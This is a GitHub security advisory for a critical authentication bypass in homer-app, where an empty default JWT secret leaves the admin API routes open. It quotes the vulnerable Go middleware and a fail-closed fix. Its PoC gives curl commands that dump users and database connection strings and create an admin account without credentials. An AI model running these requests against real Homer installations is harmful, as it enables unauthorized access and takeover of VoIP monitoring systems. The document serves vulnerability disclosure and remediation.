---
id: "ghsa-rqcc-94gv-wjm9"
title: "GHSA-rqcc-94gv-wjm9: Homer: Complete Authentication Bypass When coordinator.jwt.secret Is Empty (Default)"
aliases:
  - "GHSA-rqcc-94gv-wjm9"
  - "CVE-2026-62253"
order: 79738992
ghsa:
  id: "GHSA-rqcc-94gv-wjm9"
  severity: "CRITICAL"
  published: "2026-10-07T16:11:58Z"
  modified: "2026-10-07T16:11:58Z"
  ecosystems:
    - "Go"
  packages:
    - "github.com/sipcapture/homer-app"
  cwes:
    - "CWE-306"
---

# GHSA-rqcc-94gv-wjm9: Homer: Complete Authentication Bypass When coordinator.jwt.secret Is Empty (Default)

| Field | Value |
| --- | --- |
| Advisory | GHSA-rqcc-94gv-wjm9 |
| Aliases | CVE-2026-62253 |
| GitHub severity | CRITICAL |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Weaknesses | [CWE-306](https://cwe.mitre.org/data/definitions/306.html) |
| Published | 2026-10-07T16:11:58Z |
| Modified | 2026-10-07T16:11:58Z |
| Reviewed by GitHub | 2026-10-07T16:11:58Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Go | github.com/sipcapture/homer-app | introduced 0, fixed 0.0.0-20260625093330-5e90809657c9 |  |

## Details

##### Summary
Both JWT middleware functions (`JWTMiddleware` and `JWTMiddlewareV4`) immediately return `next(c)` when `jwtSecret == ""`. The JWT secret defaults to an empty string. On a default installation, all protected API endpoints under `/api/v1`, `/api/v3`, and `/api/v4` are completely unauthenticated.

##### Details
**`coordinator/handlers/auth.go` lines 298-304:**
```go
func (h *Auth) JWTMiddleware() echo.MiddlewareFunc {
    return func(next echo.HandlerFunc) echo.HandlerFunc {
        return func(c echo.Context) error {
            if h.jwtSecret == "" {
                return next(c)  // bypass — no validation performed
            }
```

**`coordinator/handlers/auth_v4_helpers.go` lines 177-182:**
```go
func (h *Auth) JWTMiddlewareV4() echo.MiddlewareFunc {
    return func(next echo.HandlerFunc) echo.HandlerFunc {
        return func(c echo.Context) error {
            if h.jwtSecret == "" {
                return next(c)  // same bypass
```

**`coordinator/coordinator.go` lines 315-317:**
```go
if c.config.JWT.Secret != "" {
    protected.Use(authHandler.JWTMiddleware())  // middleware not even registered when secret is empty
}
```

**`config/config.go` line 845:** `Secret` field struct tag has `default:""`.
The example config ships a placeholder value, but the Go struct default (used when no config is provided) is empty.

##### PoC
```bash
# On a default Homer installation (no JWT secret configured), all protected routes are open:
curl http://<homer-host>/api/v3/users
# Returns full user list with no credentials

curl http://<homer-host>/api/v3/databases
# Returns all database connection strings

curl -X POST http://<homer-host>/api/v3/users \
  -H 'Content-Type: application/json' \
  -d '{"username":"attacker","password":"pw","partid":10,"usergroup":"admin"}'
# Creates a new admin user with no credentials
```

##### Impact
Missing Authentication for Critical Function (CWE-306). On a default Homer installation with no JWT secret configured, every admin API endpoint is completely unauthenticated. Attackers can read/write all configuration, users, database connections, and stored VoIP call data.

##### Fix
Fail closed: if `JWT.Secret` is empty at startup, abort with a fatal error requiring the operator to set a strong secret. Remove the empty-string shortcircuit from both middleware functions:
```go
if h.jwtSecret == "" {
    log.Fatal("coordinator.jwt.secret must be set to a non-empty value")
}
```

If possible, please apply for a CVE number when posting.

## References

- WEB: <https://github.com/sipcapture/homer/security/advisories/GHSA-rqcc-94gv-wjm9>
- WEB: <https://github.com/sipcapture/homer/pull/839>
- WEB: <https://github.com/sipcapture/homer/commit/5e90809657c9df321db191a69c6050f873f5646b>
- PACKAGE: <https://github.com/sipcapture/homer>
- WEB: <https://github.com/sipcapture/homer/releases/tag/11.0.283>
